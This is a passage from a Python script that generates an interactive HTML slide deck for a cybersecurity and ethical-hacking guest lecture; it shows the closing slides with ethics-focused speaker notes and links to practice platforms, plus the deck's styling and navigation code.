            "banner_type": "banner-lime",
            "notes": {
                "say": "Look around this room. The next elite security researcher, the next founder of a cybersecurity company, or the engineer who protects an electrical grid from a catastrophic state-sponsored attack is sitting right here today. The question is never whether you can hack. The question is whether you can understand systems deeply enough to break them, and possess the character, ethics, and engineering discipline to defend them.",
                "simple": "True engineering mastery is having the power to dismantle a system, paired with the responsibility to protect it.",
                "analogy": "A martial arts master who has the skill to inflict damage, but dedicates their life to discipline, defense, and protecting others.",
                "question": "What kind of engineer do you want to become?",
                "transition": "Let's close with our core engineering mantra."
            }
        },
        # SLIDE 42
        {
            "id": 42,
            "tag": "Closing & Open Floor :: Think Break Build Defend",
            "title": "THINK. BREAK. BUILD. DEFEND.",
            "color": "var(--border-lime)",
            "layout": "grid-2",
            "cards": [
                {
                    "title": "[ RECOMMENDED PRACTICE PLATFORMS ]",
                    "type": "card-cyan",
                    "content": """<ul>
                        <li><strong>TryHackMe:</strong> https://tryhackme.com (Guided security paths)</li>
                        <li><strong>Hack The Box:</strong> https://hackthebox.com (Industrial standard labs)</li>
                        <li><strong>PortSwigger Web Academy:</strong> https://portswigger.net/web-security</li>
                        <li><strong>OverTheWire Wargames:</strong> https://overthewire.org (Linux Bandit)</li>
                        <li><strong>MITRE ATT&CK Framework:</strong> https://attack.mitre.org</li>
                    </ul>"""
                },
                {
                    "title": "[ CONNECT & START YOUR LAB ]",
                    "type": "code-card",
                    "content": """<pre class="code-block">$ echo 'Stay curious. Stay ethical. Keep building.'
$ home_lab_init: active
$ ctf_participation: registered

> Thank you, engineers! The floor is now open for your questions.</pre>"""
                }
            ],
            "banner": "THANK YOU! Open Floor Q&A Session. Let's discuss exploits, careers, labs, and cyber warfare.",
            "banner_type": "banner-lime",
            "notes": {
                "say": "Thank you so much for your intense energy and participation today! Remember these four words: THINK. BREAK. BUILD. DEFEND. Check out the practice links on screen—start with TryHackMe and PortSwigger Web Academy. Build your own home lab on virtual machines. The floor is now completely open for your questions. Let's discuss anything from exploits and careers to cyber warfare and bug bounties!",
                "simple": "The presentation has concluded and the session transitions into an open, engaging Q&A discussion.",
                "analogy": "Finishing a masterclass and opening the workshop floor for students to inspect the tools and ask technical questions.",
                "question": "What is the first security topic or project you plan to explore after this lecture?",
                "transition": "Conclude the presentation and invite student questions."
            }
        }
    ]

    html_out = []
    html_out.append("""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Cybersecurity & Ethical Hacking :: Guest Lecture Master Deck</title>
<style>
  :root {
    --bg-dark: #070a12;
    --bg-card: #0d1527;
    --bg-code: #050811;
    --border-cyan: #00e5ff;
    --border-lime: #39ff14;
    --border-red: #ff3366;
    --border-amber: #ffaa00;
    --text-white: #f0f6fc;
    --text-muted: #94a3b8;
    --text-cyan: #00e5ff;
    --text-lime: #39ff14;
    --text-red: #ff506e;
    --text-amber: #ffb92d;
    --font-mono: 'Consolas', 'Courier New', monospace;
    --font-sans: 'Segoe UI', system-ui, -apple-system, sans-serif;
  }

  * { box-sizing: border-box; margin: 0; padding: 0; }
  body {
    background-color: var(--bg-dark);
    color: var(--text-white);
    font-family: var(--font-sans);
    overflow: hidden;
    height: 100vh;
    width: 100vw;
    display: flex;
    flex-direction: column;
  }

  #deck-container {
    flex: 1;
    position: relative;
    width: 100%;
    height: 100%;
    overflow: hidden;
  }

  .slide {
    position: absolute;
    top: 0; left: 0;
    width: 100%; height: 100%;
    opacity: 0;
    visibility: hidden;
    transition: opacity 0.3s ease, transform 0.3s ease;
    transform: scale(0.98);
    display: flex;
    flex-direction: column;
    padding: 2.2rem 3.5rem 3.5rem 3.5rem;
    overflow-y: auto;
  }

  .slide.active {
    opacity: 1;
    visibility: visible;
    transform: scale(1);
    z-index: 10;
  }

  .slide-header {
    margin-bottom: 1rem;
    border-bottom: 2px solid var(--border-cyan);
    padding-bottom: 0.5rem;
  }
  .slide-tag {
    font-family: var(--font-mono);
    font-size: 0.85rem;
    font-weight: bold;
    letter-spacing: 0.15em;
    text-transform: uppercase;
    color: var(--text-cyan);
  }
  .slide-title {
    font-size: 1.95rem;
    font-weight: 800;
    color: var(--text-white);
    letter-spacing: -0.02em;
    margin-top: 0.2rem;
  }

  .grid-2 { display: grid; grid-template-columns: 1fr 1fr; gap: 1.5rem; flex: 1; }
  .grid-3 { display: grid; grid-template-columns: 1fr 1fr 1fr; gap: 1.2rem; flex: 1; }
  .grid-4 { display: grid; grid-template-columns: 1fr 1fr 1fr 1fr; gap: 1rem; flex: 1; }
  .grid-6 { display: grid; grid-template-columns: repeat(3, 1fr); grid-template-rows: repeat(2, 1fr); gap: 1rem; flex: 1; }

  .card {
    background: var(--bg-card);
    border: 1.5px solid var(--border-cyan);
    border-radius: 8px;
    padding: 1.2rem;
    display: flex;
    flex-direction: column;
    box-shadow: 0 8px 24px rgba(0, 0, 0, 0.4);
    position: relative;
  }
  .card.code-card { background: var(--bg-code); border-color: var(--border-lime); font-family: var(--font-mono); }
  .card.card-red { border-color: var(--border-red); }
  .card.card-lime { border-color: var(--border-lime); }
  .card.card-amber { border-color: var(--border-amber); }
  .card.card-cyan { border-color: var(--border-cyan); }

  .card-title {
    font-size: 1.05rem;
    font-weight: 700;
    color: var(--text-cyan);
    margin-bottom: 0.8rem;
    font-family: var(--font-mono);
    border-bottom: 1px solid rgba(255, 255, 255, 0.08);
    padding-bottom: 0.4rem;
  }
  .card.card-red .card-title { color: var(--text-red); }
  .card.card-lime .card-title { color: var(--text-lime); }
  .card.card-amber .card-title { color: var(--text-amber); }

  .card-body {
    flex: 1;
    font-size: 0.92rem;
    line-height: 1.5;
    color: var(--text-white);
  }
  .card-body ul { list-style: none; }
  .card-body li {
    margin-bottom: 0.5rem;
    position: relative;
    padding-left: 1.2rem;
  }
  .card-body li::before {
    content: ">";
    position: absolute;
    left: 0;
    color: var(--text-cyan);
    font-family: var(--font-mono);
    font-weight: bold;
  }
  .card.card-red .card-body li::before { color: var(--text-red); }
  .card.card-lime .card-body li::before { color: var(--text-lime); }
  .card.card-amber .card-body li::before { color: var(--text-amber); }

  pre.code-block {
    background: var(--bg-code);
    border: 1px solid rgba(57, 255, 20, 0.3);
    border-radius: 6px;
    padding: 0.8rem;
    font-family: var(--font-mono);
    font-size: 0.82rem;
    color: var(--text-lime);
    overflow-x: auto;
    line-height: 1.4;
    white-space: pre-wrap;
  }

  .footer-banner {
    margin-top: 1rem;
    background: var(--bg-card);
    border: 1.5px solid var(--border-lime);
    border-radius: 6px;
    padding: 0.5rem 1.2rem;
    font-size: 0.88rem;
    font-weight: bold;
    color: var(--text-lime);
    text-align: center;
    letter-spacing: 0.02em;
  }
  .footer-banner.banner-red { border-color: var(--border-red); color: var(--text-red); }
  .footer-banner.banner-cyan { border-color: var(--border-cyan); color: var(--text-cyan); }
  .footer-banner.banner-amber { border-color: var(--border-amber); color: var(--text-amber); }

  #hud-bar {
    height: 48px;
    background: #050811;
    border-top: 1px solid rgba(0, 229, 255, 0.3);
    display: flex;
    align-items: center;
    justify-content: space-between;
    padding: 0 1.5rem;
    z-index: 100;
    font-family: var(--font-mono);
    font-size: 0.85rem;
  }

  .hud-btn {
    background: var(--bg-card);
    border: 1px solid var(--border-cyan);
    color: var(--text-cyan);
    padding: 0.3rem 0.8rem;
    border-radius: 4px;
    font-family: var(--font-mono);
    font-size: 0.8rem;
    cursor: pointer;
    transition: all 0.2s ease;
  }
  .hud-btn:hover {
    background: var(--border-cyan);
    color: #000;
    box-shadow: 0 0 10px var(--border-cyan);
  }
  .hud-btn.active {
    background: var(--border-lime);
    color: #000;
    border-color: var(--border-lime);
  }

  .btn-choice {
    display: block;
    width: 100%;
    text-align: left;
    background: #111827;
    border: 1px solid #374151;
    color: #fff;
    padding: 0.6rem 1rem;
    border-radius: 4px;
    margin-bottom: 0.5rem;
    cursor: pointer;
    font-family: var(--font-mono);
    font-size: 0.85rem;
    transition: all 0.2s;
  }
  .btn-choice:hover {
    border-color: var(--border-cyan);
    background: #1f2937;
  }

  #notes-drawer {
    position: fixed;
    right: -450px;
    top: 0;
    width: 450px;
    height: calc(100% - 48px);
    background: #0a0f1d;
    border-left: 2px solid var(--border-lime);
    box-shadow: -10px 0 30px rgba(0,0,0,0.8);
    z-index: 200;
    padding: 1.5rem;
    overflow-y: auto;
    transition: right 0.3s cubic-bezier(0.4, 0, 0.2, 1);
    font-size: 0.9rem;
  }
  #notes-drawer.open { right: 0; }
  .note-section { margin-bottom: 1.2rem; }
  .note-header {
    font-family: var(--font-mono);
    font-size: 0.8rem;
    color: var(--text-lime);
    text-transform: uppercase;
    letter-spacing: 0.1em;
    margin-bottom: 0.3rem;
    border-bottom: 1px solid rgba(57, 255, 20, 0.2);
    padding-bottom: 0.2rem;
  }
  .note-content { color: #cbd5e1; line-height: 1.5; }

  .slide-img {
    width: 100%;
    height: 180px;
    object-fit: cover;
    border-radius: 6px;
    border: 1px solid var(--border-cyan);
    margin-top: 0.5rem;
  }
</style>
</head>
<body>

<div id="deck-container">
""")

    for idx, s in enumerate(slides_data):
        active_cls = " active" if idx == 0 else ""
        header_color = s.get("color", "var(--border-cyan)")
        banner_cls = s.get("banner_type", "banner-lime")

        cards_html = ""
        for c in s["cards"]:
            card_type = c.get("type", "card-cyan")
            cards_html += f"""
            <div class="card {card_type}">
                <div class="card-title">{c['title']}</div>
                <div class="card-body">{c['content']}</div>
            </div>"""

        slide_html = f"""
        <div class="slide{active_cls}" id="slide-{s['id']}" data-slide-index="{idx}">
            <div class="slide-header" style="border-color: {header_color};">
                <div class="slide-tag" style="color: {header_color};">{s['tag']}</div>
                <div class="slide-title">{s['title']}</div>
            </div>
            <div class="{s['layout']}">
                {cards_html}
            </div>
            <div class="footer-banner {banner_cls}">
                {s['banner']}
            </div>
        </div>"""
        html_out.append(slide_html)

    # Notes Drawer and Scripts
    html_out.append("""
</div>

<!-- Speaker Notes Drawer -->
<div id="notes-drawer">
    <div style="display:flex; justify-content:space-between; align-items:center; margin-bottom:1rem;">
        <h3 style="font-family:var(--font-mono); color:var(--text-lime);">[ PRESENTER NOTES ]</h3>
        <button class="hud-btn" onclick="toggleNotes()">[ CLOSE ]</button>
    </div>
    <div id="notes-body"></div>
</div>

<!-- HUD Bar -->
<div id="hud-bar">
    <div style="display:flex; gap:0.5rem; align-items:center;">
        <span style="color:var(--text-lime); font-weight:bold;">ANTIGRAVITY CYBER DECK</span>
        <span style="color:#475569;">|</span>
        <span id="slide-indicator" style="color:var(--text-cyan);">SLIDE 01 / 42</span>
    </div>
    <div style="display:flex; gap:0.6rem; align-items:center;">
        <button class="hud-btn" onclick="prevSlide()">[ &lt; PREV ]</button>
        <button class="hud-btn" onclick="nextSlide()">[ NEXT &gt; ]</button>
        <button class="hud-btn" id="btn-notes" onclick="toggleNotes()">[ NOTES (N) ]</button>
        <button class="hud-btn" onclick="toggleFullscreen()">[ FULLSCREEN (F) ]</button>
    </div>
</div>

<script>
const slidesData = """ + json.dumps(slides_data) + """;
let currentSlide = 0;
const totalSlides = slidesData.length;

function showSlide(index) {
    if (index < 0 || index >= totalSlides) return;
    document.querySelectorAll('.slide').forEach((el, idx) => {
        el.classList.toggle('active', idx === index);
    });
    currentSlide = index;
    const formattedCurrent = String(currentSlide + 1).padStart(2, '0');
    const formattedTotal = String(totalSlides).padStart(2, '0');
    document.getElementById('slide-indicator').innerText = `SLIDE ${formattedCurrent} / ${formattedTotal}`;
    updateNotes();
}

function nextSlide() {
    if (currentSlide < totalSlides - 1) {
        showSlide(currentSlide + 1);
    }
}

function prevSlide() {
    if (currentSlide > 0) {
        showSlide(currentSlide - 1);
    }
}

function updateNotes() {
    const s = slidesData[currentSlide];
    if (!s || !s.notes) return;
    const n = s.notes;
    document.getElementById('notes-body').innerHTML = `
        <div class="note-section">
            <div class="note-header">1. What to Say</div>
            <div class="note-content">${n.say}</div>
        </div>
        <div class="note-section">
            <div class="note-header">2. Simple Explanation</div>
            <div class="note-content">${n.simple}</div>
        </div>
        <div class="note-section">
            <div class="note-header">3. Real-World Analogy</div>
            <div class="note-content">${n.analogy}</div>
        </div>
        <div class="note-section">
            <div class="note-header">4. Audience Question</div>
            <div class="note-content">${n.question}</div>
        </div>
        <div class="note-section">
            <div class="note-header">5. Transition</div>
            <div class="note-content">${n.transition}</div>
        </div>
    `;
}

function toggleNotes() {
    const drawer = document.getElementById('notes-drawer');
    const btn = document.getElementById('btn-notes');
    drawer.classList.toggle('open');
    btn.classList.toggle('active', drawer.classList.contains('open'));
    if (drawer.classList.contains('open')) {
        updateNotes();
    }
}

function toggleFullscreen() {
    if (!document.fullscreenElement) {
        document.documentElement.requestFullscreen();
    } else {
        if (document.exitFullscreen) {
            document.exitFullscreen();
        }
    }
}

// Keyboard shortcuts
window.addEventListener('keydown', (e) => {
    if (e.key === 'ArrowRight' || e.key === ' ' || e.key === 'PageDown') {
        nextSlide();
    } else if (e.key === 'ArrowLeft' || e.key === 'PageUp') {
        prevSlide();
    } else if (e.key.toLowerCase() === 'n') {
        toggleNotes();
    } else if (e.key.toLowerCase() === 'f') {
        toggleFullscreen();
    }
});

// Interactive Demo Handler
function selectDemo(option, isCorrect) {
    const feedback = document.getElementById('demo-feedback');
    if (isCorrect) {
        feedback.innerHTML = '<span style="color:var(--text-lime); font-weight:bold;">[CORRECT] Option B selected! Reconnaissance maps the perimeter before risking detection.</span>';
    } else {
        feedback.innerHTML = '<span style="color:var(--text-red); font-weight:bold;">[INCORRECT] Amateur mistake! Brute force/destruction triggers WAF bans and causes noise.</span>';
    }
}

// CTF Timer
let ctfInterval = null;
let ctfSeconds = 300;
function startCtfTimer() {
    if (ctfInterval) clearInterval(ctfInterval);
    ctfSeconds = 300;
    ctfInterval = setInterval(() => {
        if (ctfSeconds <= 0) {
            clearInterval(ctfInterval);
            document.getElementById('ctf-timer-display').innerText = "00:00 [TIME UP!]";
            return;
        }
        ctfSeconds--;
        const m = String(Math.floor(ctfSeconds / 60)).padStart(2, '0');
        const s = String(ctfSeconds % 60).padStart(2, '0');
        document.getElementById('ctf-timer-display').innerText = `${m}:${s}`;
    }, 1000);
}

function decodeCtfBase64() {
    const input = document.getElementById('ctf-input').value.trim();
    const output = document.getElementById('ctf-output');
    try {
        const decoded = atob(input);
        output.innerText = "Decoded: " + decoded;
    } catch(e) {
        output.innerText = "Error: Invalid Base64 string.";
    }
}

function selectGame(decisionNum, isCorrect) {
    const feedback = document.getElementById('game-feedback');
    if (isCorrect) {
        feedback.innerHTML = '<span style="color:var(--text-lime); font-weight:bold;">[EXCELLENT RESPONSE] Domain Controller isolated. Preserved memory and severed lateral C2 spreading!</span>';
    } else {
        feedback.innerHTML = '<span style="color:var(--text-red); font-weight:bold;">[CRITICAL ERROR] Delaying or wiping destroys forensic evidence and guarantees total infrastructure loss!</span>';
    }
}

// Initial setup
showSlide(0);
</script>
</body>
</html>
""")

    output_html_path = "cybersecurity_presentation.html"
    with open(output_html_path, "w", encoding="utf-8") as f:
        f.write("\n".join(html_out))
    print(f"Interactive HTML presentation created: {output_html_path}")

if __name__ == "__main__":
    generate_interactive_presentation()
